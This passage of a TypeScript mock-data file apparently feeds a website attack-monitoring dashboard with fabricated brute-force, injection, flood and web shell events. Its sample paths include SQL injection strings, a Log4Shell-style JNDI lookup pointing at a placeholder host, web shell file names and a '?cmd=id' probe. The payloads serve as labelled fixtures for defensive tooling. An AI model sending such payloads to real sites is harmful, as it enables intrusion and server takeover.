      kind: 'bruteForce',
      address: '203.0.113.45',
      firstSeenAtUnixMs: now - 6 * HOUR,
      lastSeenAtUnixMs: now - 40 * 60_000,
      count: 238,
      samplePaths: ['/wp-login.php', '/xmlrpc.php'],
      blocked: false,
      country: 'RU',
    },
    {
      id: 39,
      siteId: 'blog',
      kind: 'injection',
      address: '192.0.2.77',
      firstSeenAtUnixMs: now - 9 * HOUR,
      lastSeenAtUnixMs: now - 8 * HOUR,
      count: 17,
      samplePaths: ["/search?q=' OR 1=1--", '/?id=1 UNION SELECT', '/${jndi:ldap://x.example/a}'],
      blocked: false,
      country: 'CN',
    },
    {
      id: 38,
      siteId: 'shop',
      kind: 'flood',
      address: '2001:db8:85a3::8a2e:370:7334',
      firstSeenAtUnixMs: now - 20 * HOUR,
      lastSeenAtUnixMs: now - 19 * HOUR,
      count: 9120,
      samplePaths: ['/'],
      blocked: false,
    },
  ];
}

/** The path of the shell attack's that answered: its newest request, a POST that got a 200. */
export const ANSWERED_SHELL = '/wp-content/uploads/2026/12/wp-update.php';

/** A web shell hunt on blog in the last hour, one of whose paths answered (T030). */
export function shellAttack(now: number): AttackEventInfo {
  return {
    id: 42,
    siteId: 'blog',
    kind: 'shell',
    address: '203.0.113.99',
    firstSeenAtUnixMs: now - 50 * 60_000,
    lastSeenAtUnixMs: now - 60_000,
    count: 9,
    samplePaths: [ANSWERED_SHELL, '/c99.php', '/uploads/shell.php', '/?cmd=id'],
    blocked: false,
    country: 'US',
  };
}

/** Attacks from before the last day, which only an attack's details name (as its address's others). */
function earlierAttacks(now: number): AttackEventInfo[] {
  return [
    {
      id: 30,
      siteId: 'shop',
      kind: 'injection',
      address: '198.51.100.23',
      firstSeenAtUnixMs: now - 2 * DAY - HOUR,
      lastSeenAtUnixMs: now - 2 * DAY,
      count: 24,
      samplePaths: ["/?s=' OR '1'='1"],
      blocked: false,
      country: 'NL',
    },
  ];
}

const AGENTS: Record<AttackKind, readonly string[]> = {
  scan: ['Mozilla/5.0 zgrab/0.x', 'curl/8.5.0'],
  bruteForce: ['python-requests/2.32.3'],
  flood: ['Go-http-client/1.1'],
  injection: ['sqlmap/1.8.2#stable (https://sqlmap.org)'],
  shell: ['Mozilla/5.0 zgrab/0.x'],
  trap: ['Mozilla/5.0 (compatible; Nmap Scripting Engine)'],
  firewall: ['sqlmap/1.8.2#stable (https://sqlmap.org)'],
};

/** Up to 25 requests, newest first, spread over the attack, cycling through its sample paths. */
function sampleRequests(event: AttackEventInfo): AttackRequestInfo[] {
  const shown = Math.min(25, event.count);
  const span = Math.max(1, event.lastSeenAtUnixMs - event.firstSeenAtUnixMs);
  const agents = AGENTS[event.kind];
  return Array.from({ length: shown }, (_, i) => {
    const path = event.samplePaths[i % event.samplePaths.length] ?? '/';
    const status =
      event.kind === 'injection'
        ? 403
        : event.kind === 'scan'
          ? path.startsWith('/wp-config')
            ? 200
            : 404
          : event.kind === 'shell'
            ? i === 0
              ? 200
              : 404
            : event.kind === 'trap'
              ? 404
              : 200;
    return {
      atUnixMs: event.lastSeenAtUnixMs - Math.round((span / shown) * i),
      method:
        event.kind === 'bruteForce' || (event.kind === 'shell' && i === 0)
          ? 'POST'
          : i % 3 === 2
            ? 'HEAD'
            : 'GET',
      path,
      status,
      host: `${event.siteId}.example.com`,
      userAgent: agents[i % agents.length],
    };
  });
}

/** Most first, ties in the order first seen. */
function tally(values: string[]): { value: string; count: number }[] {
  const counts = new Map<string, number>();
  for (const value of values) counts.set(value, (counts.get(value) ?? 0) + 1);
  return [...counts].map(([value, count]) => ({ value, count })).sort((a, b) => b.count - a.count);
}

export { EMPTY_TOTALS };
